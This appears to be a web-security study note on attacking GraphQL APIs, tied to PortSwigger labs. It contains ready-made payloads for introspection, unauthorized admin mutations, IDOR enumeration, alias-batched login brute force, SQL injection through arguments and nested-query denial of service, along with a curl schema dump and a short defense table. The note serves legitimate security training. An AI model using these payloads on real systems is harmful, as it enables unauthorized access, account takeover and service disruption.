# 📊 GraphQL API Attacks
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** A GraphQL endpoint (`/graphql`, `/api`, `/v1/graphql`) exposes queries/mutations with weak introspection, authorization, or input handling.
>
> **FLOW:** FIND ENDPOINT → INTROSPECT SCHEMA → ABUSE QUERIES/MUTATIONS → BYPASS AUTH/LIMITS → DoS/IDOR/INJECTION
>
> **PRIMARY CHECKS:** introspection query · `__schema` · alias-based brute force · nested-query DoS
>
> **GOAL:** Map the API, access unauthorized data/mutations, bypass rate limits, and reach classic injections.

---

## 🎯 OBJECTIVE

GraphQL hands you a single, flexible endpoint. First **introspect** to get the full schema (every type, query, mutation) — then abuse it: call mutations you shouldn't, enumerate objects (IDOR), batch requests to defeat rate limits, or pass injectable args straight into backends.

---

# 🔎 01 — DISCOVERY & INTROSPECTION

> [!CHECK]
> Find the endpoint (`/graphql`, `/graphiql`, `/api`, `/query`) and test introspection.
```graphql
{ __schema { types { name fields { name } } queryType { name } mutationType { name } } }
```
```graphql
# minimal probe
{ __typename }
```
> [!TIP]
> If introspection is disabled, use **field suggestions** ("Did you mean…" errors) or **clairvoyance**/`graphql-cop` to brute-force the schema. Visualize with **GraphQL Voyager**.

---

# 💥 02 — EXPLOITATION

## Unauthorized queries / mutations
```graphql
# call a mutation that should require admin
mutation { deleteUser(id: 2) { success } }
mutation { updateUser(id: 2, role: "admin") { id role } }
# read fields not exposed in the UI
query { users { id email passwordHash isAdmin } }
```

## IDOR via arguments
```graphql
query { user(id: 1) { email } }     # iterate id: 2,3,4...
```

## Alias-based brute force / rate-limit bypass
> [!WHEN]
> Rate limiting counts *requests*, not *operations*. Pack many attempts in one request via aliases.
```graphql
mutation {
  a: login(user:"carlos", pass:"123456"){token}
  b: login(user:"carlos", pass:"password"){token}
  c: login(user:"carlos", pass:"letmein"){token}
  # ...hundreds of aliases in ONE request
}
```

## Injection through args
```graphql
# args flow to SQL/NoSQL/OS backends → classic injections apply
query { product(category: "Gifts' OR 1=1-- -") { name } }
```

## DoS — deeply nested / circular queries
```graphql
query { posts { author { posts { author { posts { author { id }}}}}} }   # amplification
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> Introspection returns the schema; a mutation/query runs without the privilege it should need; an aliased batch brute-forces a login despite "rate limiting"; or an injected arg returns extra rows / errors proving a backend injection.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Disable introspection in prod | Don't hand attackers the schema |
| Per-resolver authorization | Auth on every field/mutation, not just the endpoint |
| Query cost/depth limiting | Blocks nested-query DoS and alias abuse |
| Rate-limit by operation | Count aliased operations, not just requests |
| Validate/parameterize args | Args are user input → injection surface |

---

# ⚡ 05 — QUICK REFERENCE

| Goal | Query |
|---|---|
| Probe | `{ __typename }` |
| Introspect | `{ __schema { types { name } } }` |
| IDOR | `query { user(id:N){email} }` |
| Rate-limit bypass | aliased `login` ×N in one request |
| DoS | deeply nested/circular query |
| Tools | graphql-cop, clairvoyance, Voyager, InQL |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Introspect first — the schema is the map to everything else.** Then test each mutation/query for missing authorization (GraphQL often authenticates the endpoint but not the resolver), use **aliases** to pack many operations into one request and defeat request-based rate limits, and remember args are ordinary user input: SQLi/NoSQLi/cmdi all apply through them.

---

# 🧰 OPERATOR ARSENAL

### Introspection (full schema dump)
```bash
# save query to introspect.json, then:
curl -s https://target/graphql -H 'Content-Type: application/json' \
  -d '{"query":"query{__schema{types{name fields{name args{name type{name}}}}}}"}' | jq .
```
### Bypass disabled introspection
```text
{ __typename }                         # minimal probe
"Did you mean" field suggestions       # error-based schema recovery
clairvoyance / graphql-cop / InQL      # auto schema brute-force
GraphQL Voyager                        # visualize the dumped schema
```
### Rate-limit bypass via aliases (one request, N attempts)
```graphql
mutation {
  a: login(u:"carlos",p:"123456"){token}
  b: login(u:"carlos",p:"password"){token}
  c: login(u:"carlos",p:"letmein"){token}
}
```
### Abuse
```graphql
query { user(id:1){email role} }                 # IDOR: iterate id
mutation { updateUser(id:2,role:"admin"){id} }    # missing resolver authz
query { product(category:"x' OR 1=1-- -"){name} } # injection through args
query { a{b{a{b{a{id}}}}} }                        # nested-query DoS
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Introspected (or brute-forced schema via suggestions/clairvoyance)
> - [ ] Tested every mutation/query for missing per-resolver authz
> - [ ] IDOR via id args; injection via args (SQLi/NoSQLi/cmdi)
> - [ ] Alias batching to defeat request-based rate limits
> - [ ] Depth/cost DoS via nested queries

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
